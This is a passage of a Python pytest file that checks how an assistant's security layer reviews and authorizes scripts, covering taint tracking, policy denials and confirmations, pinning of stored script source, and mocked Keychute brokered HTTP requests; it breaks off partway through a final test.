"""Functional coverage for whole-program script review authorization."""

from __future__ import annotations

import asyncio
import json
from dataclasses import dataclass, replace
from types import SimpleNamespace
from typing import TYPE_CHECKING, Literal, cast
from unittest.mock import patch
from zoneinfo import ZoneInfo

import httpx
import pytest
from pydantic import SecretStr
from sqlalchemy import select, update

from family_assistant.config_models import (
    AppConfig,
    KeychuteConfig,
    ToolCallReviewConfig,
    ToolsConfig,
)
from family_assistant.delegation_security import DelegationSecurityLevel
from family_assistant.llm import LLMOutput
from family_assistant.llm.messages import UserMessage
from family_assistant.processing import ProcessingService, ProcessingServiceConfig
from family_assistant.scripting.errors import ScriptExecutionError
from family_assistant.security.definition_records import (
    CreationDisposition,
    definition_content_hash,
    definition_record_from_row,
    script_definition_content,
    stamp_definition,
)
from family_assistant.security.taint import (
    InMemoryTurnTaintTracker,
    SinkClass,
    SourceTrustTier,
    TaintAdjudicateCell,
    TaintPolicyConfig,
    TaintPolicyMode,
    TaintPolicyOutcome,
    TaintSource,
    TaintSourceType,
    TurnTaintState,
)
from family_assistant.services.tool_call_review import (
    MAX_REVIEWABLE_ARGUMENT_TOKENS,
    ProgramReviewResponse,
    ToolCallReviewConstraints,
    ToolCallReviewer,
    ToolCallReviewInput,
    ToolCallReviewResult,
    ToolCallReviewStatus,
    ToolCallReviewVerdict,
)
from family_assistant.storage.database import Database
from family_assistant.storage.message_history import message_history_table
from family_assistant.storage.repositories.notes import NoteReadPolicy
from family_assistant.storage.scripts import scripts_table
from family_assistant.task_worker import (
    ScriptExecutionPayload,
    handle_script_execution,
)
from family_assistant.tools.automations import create_automation_tool
from family_assistant.tools.catalog import LOCAL_TOOL_REGISTRATIONS
from family_assistant.tools.infrastructure import (
    LocalToolsProvider,
    PolicyEnforcingToolsProvider,
    TaintTrackingToolsProvider,
)
from family_assistant.tools.metadata import (
    ToolImplementation,
    ToolRegistration,
    ToolTag,
    make_local_tool_metadata,
)
from family_assistant.tools.policy import (
    PolicyEngine,
    PolicyRule,
    ToolMatcher,
    ToolPolicyConfig,
    ToolPolicyDecision,
)
from family_assistant.tools.types import (
    ConfirmationOutcome,
    ToolArguments,
    ToolDefinition,
    ToolExecutionContext,
    ToolResult,
)
from tests.mocks.mock_llm import RuleBasedMockLLMClient

if TYPE_CHECKING:
    from collections.abc import Sequence

    from sqlalchemy.ext.asyncio import AsyncEngine

    from family_assistant.interfaces import ChatInterface
    from family_assistant.llm import LLMInterface
    from family_assistant.llm.messages import LLMMessage
    from family_assistant.scripting.invocation import ScriptReviewContext
    from family_assistant.security.taint import TaintMetadata
    from family_assistant.storage.types import ReviewRejectionNoticeDict


_TRUSTED_MESSAGES = (
    UserMessage(
        content="Run the requested script.",
        taint_metadata=TurnTaintState.empty().to_metadata(),
    ),
)


@dataclass
class _ReviewCall:
    review_input: ToolCallReviewInput
    constraints: ToolCallReviewConstraints
    budget_exhausted: bool


class _RecordingReviewer:
    def __init__(
        self,
        *verdicts: ToolCallReviewVerdict,
        block_call: int | None = None,
        watched_tools: tuple[str, ...] = (),
    ) -> None:
        self._verdicts = list(verdicts)
        self.block_call = block_call
        self.watched_tools = watched_tools
        self.calls: list[_ReviewCall] = []
        self.entered = asyncio.Event()
        self.release = asyncio.Event()

    async def review_tool_call(
        self,
        review_input: ToolCallReviewInput,
        constraints: ToolCallReviewConstraints,
        *,
        budget_exhausted: bool = False,
    ) -> ToolCallReviewResult:
        call_index = len(self.calls)
        self.calls.append(
            _ReviewCall(
                review_input=review_input,
                constraints=constraints,
                budget_exhausted=budget_exhausted,
            )
        )
        if self.block_call == call_index:
            self.entered.set()
            await self.release.wait()
        if call_index >= len(self._verdicts):
            raise AssertionError(f"Unexpected review call {call_index + 1}")
        verdict = self._verdicts[call_index]
        return ToolCallReviewResult(
            verdict=verdict,
            reason=f"Recording reviewer returned {verdict.value}.",
            status=ToolCallReviewStatus.MODEL_VERDICT,
            latency_ms=0,
            used_fallback=False,
            watched_tools=self.watched_tools
            if verdict is ToolCallReviewVerdict.ALLOW_WATCHED
            else (),
        )


class _ConfirmationRecorder:
    def __init__(self) -> None:
        self.calls: list[tuple[str, ToolArguments]] = []

    async def __call__(
        self,
        interface_type: str,
        conversation_id: str,
        turn_id: str | None,
        tool_name: str,
        call_id: str,
        tool_args: ToolArguments,
        timeout_seconds: float,
        context: ToolExecutionContext,
    ) -> ConfirmationOutcome:
        del (
            interface_type,
            conversation_id,
            turn_id,
            call_id,
            timeout_seconds,
            context,
        )
        self.calls.append((tool_name, tool_args))
        return ConfirmationOutcome(kind="approved")


def _real_registration(name: str) -> ToolRegistration:
    return next(
        registration
        for registration in LOCAL_TOOL_REGISTRATIONS
        if registration.name == name
    )


def _registration(
    name: str,
    implementation: ToolImplementation,
    *,
    tags: Sequence[ToolTag],
    properties: dict[str, object] | None = None,
    deterministic: bool = True,
) -> ToolRegistration:
    definition = cast(
        "ToolDefinition",
        {
            "type": "function",
            "function": {
                "name": name,
                "description": f"Test tool {name}.",
                "parameters": {
                    "type": "object",
                    "properties": properties or {},
                },
            },
        },
    )
    return ToolRegistration(
        definition=definition,
        implementation=implementation,
        metadata=make_local_tool_metadata((
            *((ToolTag.SCRIPT_DETERMINISTIC,) if deterministic else ()),
            *tags,
        )),
    )


def _review_rule(
    name: str,
    decision: ToolPolicyDecision,
    *,
    priority: int = 10,
) -> PolicyRule:
    return PolicyRule(
        match=ToolMatcher(names=[name]),
        decision=decision,
        priority=priority,
        description=f"{name} test policy is {decision.value}.",
    )


def _provider(
    registrations: Sequence[ToolRegistration],
    *,
    reviewer: _RecordingReviewer | ToolCallReviewer | None,
    rules: Sequence[PolicyRule],
    default_decision: ToolPolicyDecision = ToolPolicyDecision.ALLOW,
    taint_policy: TaintPolicyConfig | None = None,
) -> TaintTrackingToolsProvider:
    local = LocalToolsProvider(registrations=registrations)
    policy = PolicyEnforcingToolsProvider(
        local,
        PolicyEngine.from_policy_config(
            ToolPolicyConfig(
                default_decision=default_decision,
                rules=list(rules),
            )
        ),
    )
    review_config = ToolCallReviewConfig(timeout_seconds=1)
    return TaintTrackingToolsProvider(
        policy,
        taint_policy=taint_policy or TaintPolicyConfig(mode=TaintPolicyMode.ENFORCE),
        tool_call_reviewer=cast("ToolCallReviewer | None", reviewer),
        review_config=review_config,
        include_aggregated_context=False,
    )


def _unknown_external_state() -> TurnTaintState:
    return TurnTaintState.empty().add_source(
        TaintSource(
            source_type=TaintSourceType.EMAIL,
            source_id="external-message",
            tier=SourceTrustTier.UNKNOWN_EXTERNAL,
            labels=frozenset({"source_unknown_external"}),
            reason="External test content.",
        )
    )


def _context(
    db_engine: AsyncEngine,
    provider: TaintTrackingToolsProvider,
    *,
    state: TurnTaintState | None = None,
    confirmation: _ConfirmationRecorder | None = None,
    app_config: AppConfig | None = None,
) -> ToolExecutionContext:
    tracker = InMemoryTurnTaintTracker(state or TurnTaintState.empty())
    processing_service = SimpleNamespace(
        tools_provider=provider,
        app_config=app_config or AppConfig(),
    )
    return ToolExecutionContext(
        interface_type="test",
        conversation_id="script-review-conversation",
        user_name="Test User",
        turn_id="script-review-turn",
        db_context=Database(db_engine),
        processing_service=cast("ProcessingService", processing_service),
        clock=None,
        plugins=None,
        event_sources=None,
        attachment_registry=None,
        credential_resolvers=None,
        api_backend=None,
        timezone=ZoneInfo("UTC"),
        tools_provider=provider,
        request_confirmation_callback=confirmation,
        taint_tracker=tracker,
        taint_policy_snapshot=tracker.snapshot(),
        tool_call_review_messages=_TRUSTED_MESSAGES,
        processing_profile_id="script-review-profile",
    )


def _script_contexts(
    review_input: ToolCallReviewInput,
) -> tuple[ScriptReviewContext, ...]:
    current = (review_input.script,) if review_input.script is not None else ()
    return (*review_input.enclosing_scripts, *current)


def _assert_program_source(review_input: ToolCallReviewInput, source: str) -> None:
    assert source in {context.source for context in _script_contexts(review_input)}


async def _execute_script(
    provider: TaintTrackingToolsProvider,
    context: ToolExecutionContext,
    *,
    script: str | None = None,
    name: str | None = None,
    globals: ToolArguments | None = None,
    parameters: ToolArguments | None = None,
    call_id: str = "outer-script",
) -> str | ToolResult:
    arguments: ToolArguments = {}
    if script is not None:
        arguments["script"] = script
    if name is not None:
        arguments["name"] = name
    if globals is not None:
        arguments["globals"] = globals
    if parameters is not None:
        arguments["parameters"] = parameters
    return await provider.execute_tool(
        "execute_script",
        arguments,
        context,
        call_id,
    )


@pytest.mark.asyncio
async def test_program_reaching_a_gate_is_reviewed_before_it_runs(
    db_engine: AsyncEngine,
) -> None:
    effects: list[str] = []

    async def ordinary_effect(value: str) -> str:
        effects.append(value)
        return "done"

    source = 'ordinary_effect(value="inside")'
    reviewer = _RecordingReviewer(ToolCallReviewVerdict.ALLOW)
    provider = _provider(
        [
            _real_registration("execute_script"),
            _registration(
                "ordinary_effect",
                cast("ToolImplementation", ordinary_effect),
                tags=(ToolTag.STATE_CHANGING, ToolTag.OUTPUT_TRUSTED),
                properties={"value": {"type": "string"}},
            ),
        ],
        reviewer=reviewer,
        rules=[_review_rule("ordinary_effect", ToolPolicyDecision.REVIEW)],
    )
    context = _context(db_engine, provider)

    await _execute_script(provider, context, script=source)

    assert effects == ["inside"]
    assert [call.review_input.descriptor.name for call in reviewer.calls] == [
        "execute_script"
    ]
    review = reviewer.calls[0].review_input
    assert review.script is not None
    assert review.script.source == source
    assert ("program_capability", "ordinary_effect") in {
        (item.kind, item.identifier) for item in review.policy_contexts
    }


@pytest.mark.asyncio
async def test_program_review_carries_only_policy_rules_for_reachable_tools(
    db_engine: AsyncEngine,
) -> None:
    async def ordinary_effect(value: str) -> str:
        return value

    async def unrelated_tool() -> str:
        return "unused"

    reviewer = _RecordingReviewer(ToolCallReviewVerdict.ALLOW)
    provider = _provider(
        [
            _real_registration("execute_script"),
            _registration(
                "ordinary_effect",
                cast("ToolImplementation", ordinary_effect),
                tags=(ToolTag.STATE_CHANGING, ToolTag.OUTPUT_TRUSTED),
                properties={"value": {"type": "string"}},
            ),
            _registration(
                "unrelated_tool",
                cast("ToolImplementation", unrelated_tool),
                tags=(ToolTag.READ_ONLY, ToolTag.OUTPUT_TRUSTED),
            ),
        ],
        reviewer=reviewer,
        rules=[
            _review_rule("ordinary_effect", ToolPolicyDecision.REVIEW),
            _review_rule("unrelated_tool", ToolPolicyDecision.REVIEW),
        ],
    )
    context = _context(db_engine, provider)

    await _execute_script(provider, context, script='ordinary_effect(value="x")')

    script = reviewer.calls[0].review_input.script
    assert script is not None
    rules = cast(
        "list[dict[str, dict[str, dict[str, list[str]]]]]", script.policy["rules"]
    )
    assert [rule["rule"]["match"]["names"] for rule in rules] == [["ordinary_effect"]]
    assert script.policy["default_decision"] == "allow"


@pytest.mark.parametrize(
    ("output_tag", "expected_tier"),
    [
        (ToolTag.OUTPUT_TRUSTED, SourceTrustTier.TRUSTED_USER),
        (ToolTag.OUTPUT_UNTRUSTED, SourceTrustTier.UNKNOWN_EXTERNAL),
    ],
)
@pytest.mark.asyncio
async def test_script_result_taint_is_what_the_script_read(
    db_engine: AsyncEngine,
    output_tag: ToolTag,
    expected_tier: SourceTrustTier,
) -> None:
    async def read_value() -> str:
        return "value"

    provider = _provider(
        [
            _real_registration("execute_script"),
            _registration(
                "read_value",
                cast("ToolImplementation", read_value),
                tags=(ToolTag.READ_ONLY, output_tag),
            ),
        ],
        reviewer=None,
        rules=[],
    )
    context = _context(db_engine, provider)

    result = await _execute_script(provider, context, script="read_value()")

    assert isinstance(result, ToolResult)
    assert "value" in result.get_text()
    assert context.taint_tracker is not None
    assert context.taint_tracker.snapshot().max_tier is expected_tier


@pytest.mark.asyncio
async def test_approved_program_covers_new_taint_and_ordinary_effects_once(
    db_engine: AsyncEngine,
) -> None:
    async def read_external() -> str:
        return "runtime-derived"

    source = (
        "value = read_external()\n"
        'add_or_update_note(title="Script review", content=value)'
    )
    reviewer = _RecordingReviewer(ToolCallReviewVerdict.ALLOW)
    provider = _provider(
        [
            _real_registration("execute_script"),
            _real_registration("add_or_update_note"),
            _registration(
                "read_external",
                cast("ToolImplementation", read_external),
                tags=(ToolTag.READ_ONLY, ToolTag.OUTPUT_UNTRUSTED),
            ),
        ],
        reviewer=reviewer,
        rules=[_review_rule("execute_script", ToolPolicyDecision.REVIEW)],
        taint_policy=TaintPolicyConfig(
            mode=TaintPolicyMode.ENFORCE,
            matrix_overrides={
                SourceTrustTier.UNKNOWN_EXTERNAL: {
                    SinkClass.ARTIFACT_WRITE: TaintAdjudicateCell(
                        outcome=TaintPolicyOutcome.ADJUDICATE,
                        fallback=TaintPolicyOutcome.DENY,
                    )
                }
            },
        ),
    )
    context = _context(db_engine, provider)

    await _execute_script(provider, context, script=source)

    note = await context.db_context.notes.get_by_title(
        "Script review", read_policy=NoteReadPolicy.UNRESTRICTED
    )
    assert note is not None
    assert note.content == "runtime-derived"
    assert len(reviewer.calls) == 1
    assert reviewer.calls[0].review_input.descriptor.name == "execute_script"
    reviewed_script = reviewer.calls[0].review_input.script
    assert reviewed_script is not None
    assert reviewed_script.source == source
    assert reviewed_script.inputs == {}
    assert {definition["function"]["name"] for definition in reviewed_script.tools} == {
        "execute_script",
        "add_or_update_note",
        "read_external",
    }
    assert {"llm", "llm_json", "wake_llm"}.issubset(reviewed_script.external_functions)
    assert context.taint_tracker is not None
    assert context.taint_tracker.snapshot().max_tier is SourceTrustTier.UNKNOWN_EXTERNAL


def _keychute_broker_handler(
    expected_host: str,
    expected_path: str,
    proxy_requests: list[httpx.Request],
) -> httpx.MockTransport:
    request_id = "11111111-1111-4111-8111-111111111111"
    grant_id = "22222222-2222-4222-8222-222222222222"

    def handler(request: httpx.Request) -> httpx.Response:
        assert request.url.host == "keychute.test"
        assert request.headers["authorization"] == "Bearer test-token"
        if request.url.path == "/v1/access-requests":
            body = json.loads(request.content)
            assert body["secret_name"] == "weather"
            assert body["constraints"]["origins"] == [{"host": expected_host}]
            assert body["constraints"]["path_prefixes"] == [expected_path]
            return httpx.Response(
                201, json={"request_id": request_id, "state": "pending"}
            )
        if request.url.path == f"/v1/access-requests/{request_id}/wait":
            return httpx.Response(
                200,
                json={
                    "request_id": request_id,
                    "state": "approved",
                    "grant_id": grant_id,
                },
            )
        if request.url.path == f"/v1/grants/{grant_id}":
            return httpx.Response(
                200,
                json={
                    "grant_id": grant_id,
                    "mechanism": "brokered",
                    "constraints": {
                        "origins": [{"host": expected_host}],
                        "methods": ["GET"],
                    },
                    "revoked": False,
                },
            )
        assert request.url.path == f"/v1/grants/{grant_id}/proxy{expected_path}"
        proxy_requests.append(request)
        return httpx.Response(200, content=b"ok")

    return httpx.MockTransport(handler)


@pytest.mark.asyncio
async def test_approved_program_covers_keychute_named_sink_once(
    db_engine: AsyncEngine,
) -> None:
    proxy_requests: list[httpx.Request] = []
    transport = _keychute_broker_handler("example.test", "/data", proxy_requests)
    async_client_class = httpx.AsyncClient

    source = (
        'keychute_http_request("weather", "https://example.test/data")["status_code"]'
    )
    reviewer = _RecordingReviewer(ToolCallReviewVerdict.ALLOW)
    provider = _provider(
        [_real_registration("execute_script")],
        reviewer=reviewer,
        rules=[_review_rule("execute_script", ToolPolicyDecision.REVIEW)],
        taint_policy=TaintPolicyConfig(
            mode=TaintPolicyMode.ENFORCE,
            matrix_overrides={
                SourceTrustTier.UNKNOWN_EXTERNAL: {
                    SinkClass.SANDBOX_NETWORK: TaintAdjudicateCell(
                        outcome=TaintPolicyOutcome.ADJUDICATE,
                        fallback=TaintPolicyOutcome.DENY,
                    )
                }
            },
        ),
    )
    app_config = AppConfig(
        keychute_config=KeychuteConfig(
            enabled=True,
            url="https://keychute.test",
            token=SecretStr("test-token"),
        )
    )
    context = _context(
        db_engine,
        provider,
        state=_unknown_external_state(),
        app_config=app_config,
    )

    with patch(
        "family_assistant.scripting.apis.keychute.httpx.AsyncClient",
        new=lambda **kwargs: async_client_class(transport=transport, **kwargs),
    ):
        result = await _execute_script(provider, context, script=source)

    assert len(proxy_requests) == 1
    assert len(reviewer.calls) == 1
    assert isinstance(result, ToolResult)
    assert result.data == 200
    events = await context.db_context.taint_audit_events.list_for_turn(
        "script-review-turn"
    )
    assert (
        len([
            event
            for event in events
            if event["event_type"] == "policy_evaluation"
            and event["tool_name"] == "keychute_http_request"
            and event["sink_class"] == SinkClass.SANDBOX_NETWORK.value
        ])
        == 1
    )


async def _run_watched_keychute_program(
    db_engine: AsyncEngine,
    watched_verdict: ToolCallReviewVerdict,
    *,
    taint_policy: TaintPolicyConfig | None = None,
    confirmation: _ConfirmationRecorder | None = None,
    source: str = 'keychute_http_request("weather", "https://example.test/data")',
) -> tuple[list[httpx.Request], _RecordingReviewer]:
    proxy_requests: list[httpx.Request] = []
    transport = _keychute_broker_handler("example.test", "/data", proxy_requests)
    async_client_class = httpx.AsyncClient
    reviewer = _RecordingReviewer(
        ToolCallReviewVerdict.ALLOW_WATCHED,
        watched_verdict,
        watched_tools=("keychute_http_request",),
    )

    async def read_inbox() -> str:
        return "An email from outside the household."

    provider = _provider(
        [
            _real_registration("execute_script"),
            _registration(
                "read_inbox",
                cast("ToolImplementation", read_inbox),
                tags=(ToolTag.READ_ONLY, ToolTag.OUTPUT_UNTRUSTED),
            ),
        ],
        reviewer=reviewer,
        rules=[_review_rule("execute_script", ToolPolicyDecision.REVIEW)],
        taint_policy=taint_policy,
    )
    app_config = AppConfig(
        keychute_config=KeychuteConfig(
            enabled=True,
            url="https://keychute.test",
            token=SecretStr("test-token"),
        )
    )
    context = _context(
        db_engine,
        provider,
        app_config=app_config,
        confirmation=confirmation,
    )

    with patch(
        "family_assistant.scripting.apis.keychute.httpx.AsyncClient",
        new=lambda **kwargs: async_client_class(transport=transport, **kwargs),
    ):
        await _execute_script(provider, context, script=source)
    return proxy_requests, reviewer


@pytest.mark.asyncio
async def test_watched_keychute_request_is_reviewed_on_its_arguments(
    db_engine: AsyncEngine,
) -> None:
    proxy_requests, reviewer = await _run_watched_keychute_program(
        db_engine, ToolCallReviewVerdict.ALLOW
    )

    assert len(proxy_requests) == 1
    assert [call.review_input.descriptor.name for call in reviewer.calls] == [
        "execute_script",
        "keychute_http_request",
    ]
    watched = reviewer.calls[1].review_input
    assert watched.watched_call
    assert watched.arguments["url"] == "https://example.test/data"


@pytest.mark.asyncio
async def test_denied_watched_keychute_request_is_not_sent(
    db_engine: AsyncEngine,
) -> None:
    proxy_requests, _ = await _run_watched_keychute_program(
        db_engine, ToolCallReviewVerdict.DENY
    )

    assert proxy_requests == []


@pytest.mark.asyncio
async def test_watched_keychute_allow_does_not_bypass_a_policy_confirmation(
    db_engine: AsyncEngine,
) -> None:
    # The program is approved on a trusted turn; reading untrusted content
    # then puts the request in a confirm cell. The harness cannot answer a
    # named-sink confirmation, so the confirmation the policy still requires
    # refuses the request.
    proxy_requests, reviewer = await _run_watched_keychute_program(
        db_engine,
        ToolCallReviewVerdict.ALLOW,
        taint_policy=TaintPolicyConfig(
            mode=TaintPolicyMode.ENFORCE,
            matrix_overrides={
                SourceTrustTier.UNKNOWN_EXTERNAL: {
                    SinkClass.SANDBOX_NETWORK: TaintPolicyOutcome.CONFIRM
                }
            },
        ),
        confirmation=_ConfirmationRecorder(),
        source=(
            "read_inbox()\n"
            'keychute_http_request("weather", "https://example.test/data")'
        ),
    )

    assert [call.review_input.descriptor.name for call in reviewer.calls] == [
        "execute_script",
        "keychute_http_request",
    ]
    assert proxy_requests == []


@pytest.mark.asyncio
async def test_stored_source_is_pinned_while_review_is_pending(
    db_engine: AsyncEngine,
) -> None:
    effects: list[str] = []

    async def ordinary_effect(value: str) -> str:
        effects.append(value)
        return "done"

    old_source = 'ordinary_effect(value="reviewed")'
    new_source = 'ordinary_effect(value="replacement")'
    reviewer = _RecordingReviewer(ToolCallReviewVerdict.ALLOW, block_call=0)
    provider = _provider(
        [
            _real_registration("execute_script"),
            _registration(
                "ordinary_effect",
                cast("ToolImplementation", ordinary_effect),
                tags=(ToolTag.STATE_CHANGING, ToolTag.OUTPUT_TRUSTED),
                properties={"value": {"type": "string"}},
            ),
        ],
        reviewer=reviewer,
        rules=[_review_rule("execute_script", ToolPolicyDecision.REVIEW)],
    )
    context = _context(db_engine, provider)
    await context.db_context.scripts.save(
        name="mutable-script",
        description="Stored review test",
        script_code=old_source,
        definition_taint_state=TurnTaintState.empty(),
    )

    execution = asyncio.create_task(
        _execute_script(provider, context, name="mutable-script")
    )
    await reviewer.entered.wait()
    definition_record = json.dumps(
        stamp_definition(
            content=script_definition_content(
                name="mutable-script",
                description="Stored review test",
                script_code=new_source,
                parameters_schema=None,
            ),
            taint_state=_unknown_external_state(),
        ).to_dict()
    )
    await context.db_context.execute(
        update(scripts_table)
        .where(scripts_table.c.name == "mutable-script")
        .values(
            script_code=new_source,
            definition_record=definition_record,
        )
    )
    reviewer.release.set()
    await execution

    assert effects == ["reviewed"]
    _assert_program_source(reviewer.calls[0].review_input, old_source)
    assert reviewer.calls[0].review_input.script is not None
    assert reviewer.calls[0].review_input.script.stored_name == "mutable-script"
    assert reviewer.calls[0].review_input.script.definition is not None
    assert reviewer.calls[0].review_input.script.definition.resolved


@pytest.mark.asyncio
async def test_stored_definition_imports_provenance_without_prior_sink_approval(
    db_engine: AsyncEngine,
) -> None:
    authoring_state = TurnTaintState.empty().approve_sink(
        SinkClass.SANDBOX_NETWORK,
        profile_id="coder",
    )
    current_state = TurnTaintState.empty().approve_sink(
        SinkClass.SANDBOX_NETWORK,
        profile_id="research",
    )
    provider = _provider(
        [_real_registration("execute_script")],
        reviewer=None,
        rules=[],
    )
    context = _context(db_engine, provider, state=current_state)
    await context.db_context.scripts.save(
        name="approved-in-prior-turn",
        description="Stored approval isolation test",
        script_code='print("ran")',
        definition_taint_state=authoring_state,
    )

    result = await _execute_script(
        provider,
        context,
        name="approved-in-prior-turn",
    )

    assert isinstance(result, ToolResult)
    assert context.taint_tracker is not None
    current = context.taint_tracker.snapshot()
    assert any(
        source.source_id == "script:approved-in-prior-turn"
        and source.tier is SourceTrustTier.TRUSTED_INTERNAL
        for source in current.sources
    )
    assert current.is_sink_approved(
        SinkClass.SANDBOX_NETWORK,
        profile_id="research",
    )
    assert not current.is_sink_approved(
        SinkClass.SANDBOX_NETWORK,
        profile_id="coder",
    )


@pytest.mark.asyncio
async def test_program_approval_does_not_bypass_hard_static_deny(
    db_engine: AsyncEngine,
) -> None:
    effects: list[str] = []

    async def forbidden_effect(value: str) -> str:
        effects.append(value)
        return "must not run"

    reviewer = _RecordingReviewer(ToolCallReviewVerdict.ALLOW)
    provider = _provider(
        [
            _real_registration("execute_script"),
            _registration(
                "forbidden_effect",
                cast("ToolImplementation", forbidden_effect),
                tags=(ToolTag.STATE_CHANGING, ToolTag.OUTPUT_TRUSTED),
                properties={"value": {"type": "string"}},
            ),
        ],
        reviewer=reviewer,
        rules=[
            _review_rule("execute_script", ToolPolicyDecision.REVIEW),
            PolicyRule(
                match=ToolMatcher(
                    names=["forbidden_effect"],
                    argument_equals={"value": "blocked"},
                ),
                decision=ToolPolicyDecision.DENY,
                priority=20,
                description="The exact nested effect is denied.",
            ),
        ],
    )
    context = _context(db_engine, provider)

    result = await _execute_script(
        provider,
        context,
        script='forbidden_effect(value="blocked")',
    )

    assert effects == []
    assert len(reviewer.calls) == 1
    assert isinstance(result, ToolResult)
    assert "denied by policy" in result.get_text()


@pytest.mark.asyncio
async def test_unclassified_tool_cannot_borrow_program_approval(
    db_engine: AsyncEngine,
) -> None:
    effects: list[str] = []

    async def unclassified_effect(value: str) -> str:
        effects.append(value)
        return "done"

    source = 'unclassified_effect(value="inside")'
    reviewer = _RecordingReviewer(
        ToolCallReviewVerdict.ALLOW,
        ToolCallReviewVerdict.ALLOW,
    )
    provider = _provider(
        [
            _real_registration("execute_script"),
            _registration(
                "unclassified_effect",
                cast("ToolImplementation", unclassified_effect),
                tags=(ToolTag.STATE_CHANGING, ToolTag.OUTPUT_TRUSTED),
                properties={"value": {"type": "string"}},
                deterministic=False,
            ),
        ],
        reviewer=reviewer,
        rules=[
            _review_rule("execute_script", ToolPolicyDecision.REVIEW),
            _review_rule("unclassified_effect", ToolPolicyDecision.REVIEW),
        ],
    )
    context = _context(db_engine, provider)

    await _execute_script(provider, context, script=source)

    assert effects == ["inside"]
    assert [call.review_input.descriptor.name for call in reviewer.calls] == [
        "execute_script",
        "unclassified_effect",
    ]
    _assert_program_source(reviewer.calls[1].review_input, source)
    parent = reviewer.calls[1].review_input.enclosing_scripts[-1]
    assert parent.decision == ToolCallReviewVerdict.ALLOW.value
    assert parent.review_id is not None


@pytest.mark.asyncio
async def test_program_approval_does_not_bypass_hard_static_confirmation(
    db_engine: AsyncEngine,
) -> None:
    effects: list[str] = []

    async def confirmed_effect(value: str) -> str:
        effects.append(value)
        return "done"

    reviewer = _RecordingReviewer(ToolCallReviewVerdict.ALLOW)
    confirmation = _ConfirmationRecorder()
    provider = _provider(
        [
            _real_registration("execute_script"),
            _registration(
                "confirmed_effect",
                cast("ToolImplementation", confirmed_effect),
                tags=(ToolTag.STATE_CHANGING, ToolTag.OUTPUT_TRUSTED),
                properties={"value": {"type": "string"}},
            ),
        ],
        reviewer=reviewer,
        rules=[
            _review_rule("execute_script", ToolPolicyDecision.REVIEW),
            _review_rule("confirmed_effect", ToolPolicyDecision.CONFIRM, priority=20),
        ],
    )
    context = _context(db_engine, provider, confirmation=confirmation)

    await _execute_script(
        provider,
        context,
        script='confirmed_effect(value="approved")',
    )

    assert effects == ["approved"]
    assert len(reviewer.calls) == 1
    assert confirmation.calls == [("confirmed_effect", {"value": "approved"})]


@pytest.mark.asyncio
async def test_program_approval_does_not_bypass_confirm_verdict_floor(
    db_engine: AsyncEngine,
) -> None:
    effects: list[str] = []

    async def floored_effect(value: str) -> str:
        effects.append(value)
        return "done"

    reviewer = _RecordingReviewer(ToolCallReviewVerdict.ALLOW)
    confirmation = _ConfirmationRecorder()
    provider = _provider(
        [
            _real_registration("execute_script"),
            _registration(
                "floored_effect",
                cast("ToolImplementation", floored_effect),
                tags=(ToolTag.STATE_CHANGING, ToolTag.OUTPUT_TRUSTED),
                properties={"value": {"type": "string"}},
            ),
        ],
        reviewer=reviewer,
        rules=[_review_rule("execute_script", ToolPolicyDecision.REVIEW)],
        taint_policy=TaintPolicyConfig(
            mode=TaintPolicyMode.ENFORCE,
            matrix_overrides={
                SourceTrustTier.UNKNOWN_EXTERNAL: {
                    SinkClass.ARTIFACT_WRITE: TaintAdjudicateCell(
                        outcome=TaintPolicyOutcome.ADJUDICATE,
                        fallback=TaintPolicyOutcome.CONFIRM,
                    )
                }
            },
            operator_minimum={
                SourceTrustTier.UNKNOWN_EXTERNAL: {
                    SinkClass.ARTIFACT_WRITE: TaintPolicyOutcome.CONFIRM
                }
            },
        ),
    )
    context = _context(
        db_engine,
        provider,
        state=_unknown_external_state(),
        confirmation=confirmation,
    )

    await _execute_script(
        provider,
        context,
        script='floored_effect(value="approved")',
    )

    assert effects == ["approved"]
    assert len(reviewer.calls) == 1
    assert confirmation.calls == [("floored_effect", {"value": "approved"})]


@pytest.mark.asyncio
async def test_program_approval_does_not_bypass_deny_verdict_floor(
    db_engine: AsyncEngine,
) -> None:
    effects: list[str] = []

    async def floored_effect(value: str) -> str:
        effects.append(value)
        return "must not run"

    reviewer = _RecordingReviewer(ToolCallReviewVerdict.ALLOW)
    provider = _provider(
        [
            _real_registration("execute_script"),
            _registration(
                "floored_effect",
                cast("ToolImplementation", floored_effect),
                tags=(ToolTag.STATE_CHANGING, ToolTag.OUTPUT_TRUSTED),
                properties={"value": {"type": "string"}},
            ),
        ],
        reviewer=reviewer,
        rules=[_review_rule("execute_script", ToolPolicyDecision.REVIEW)],
        taint_policy=TaintPolicyConfig(
            mode=TaintPolicyMode.ENFORCE,
            operator_minimum={
                SourceTrustTier.UNKNOWN_EXTERNAL: {
                    SinkClass.ARTIFACT_WRITE: TaintPolicyOutcome.DENY
                }
            },
        ),
    )
    context = _context(db_engine, provider, state=_unknown_external_state())

    result = await _execute_script(
        provider,
        context,
        script='floored_effect(value="blocked")',
    )

    assert effects == []
    assert len(reviewer.calls) == 1
    assert isinstance(result, ToolResult)
    assert "denied" in result.get_text().lower()


@pytest.mark.asyncio
async def test_persisted_definition_denial_is_independent_of_parent_approval(
    db_engine: AsyncEngine,
) -> None:
    async def read_external() -> str:
        return 'print("runtime-derived")'

    source = (
        "code = read_external()\n"
        'save_script(name="child", description="child", code=code)'
    )
    reviewer = _RecordingReviewer(
        ToolCallReviewVerdict.ALLOW,
        ToolCallReviewVerdict.DENY,
    )
    provider = _provider(
        [
            _real_registration("execute_script"),
            _real_registration("save_script"),
            _registration(
                "read_external",
                cast("ToolImplementation", read_external),
                tags=(ToolTag.READ_ONLY, ToolTag.OUTPUT_UNTRUSTED),
            ),
        ],
        reviewer=reviewer,
        rules=[
            _review_rule("execute_script", ToolPolicyDecision.REVIEW),
            _review_rule("save_script", ToolPolicyDecision.REVIEW),
        ],
    )
    context = _context(db_engine, provider)

    await _execute_script(provider, context, script=source)

    assert await context.db_context.scripts.get_by_name("child") is None
    assert [call.review_input.descriptor.name for call in reviewer.calls] == [
        "execute_script",
        "save_script",
    ]
    _assert_program_source(reviewer.calls[1].review_input, source)
    parent = reviewer.calls[1].review_input.enclosing_scripts[-1]
    assert parent.decision == ToolCallReviewVerdict.ALLOW.value
    assert parent.review_id is not None
    parent = reviewer.calls[1].review_input.enclosing_scripts[-1]
    assert parent.decision == ToolCallReviewVerdict.ALLOW.value
    assert parent.review_id is not None


@pytest.mark.asyncio
async def test_persisted_definition_uses_its_own_allow_to_cure(
    db_engine: AsyncEngine,
) -> None:
    async def read_external() -> str:
        return 'print("runtime-derived")'

    source = (
        "code = read_external()\n"
        'save_script(name="child", description="child", code=code)'
    )
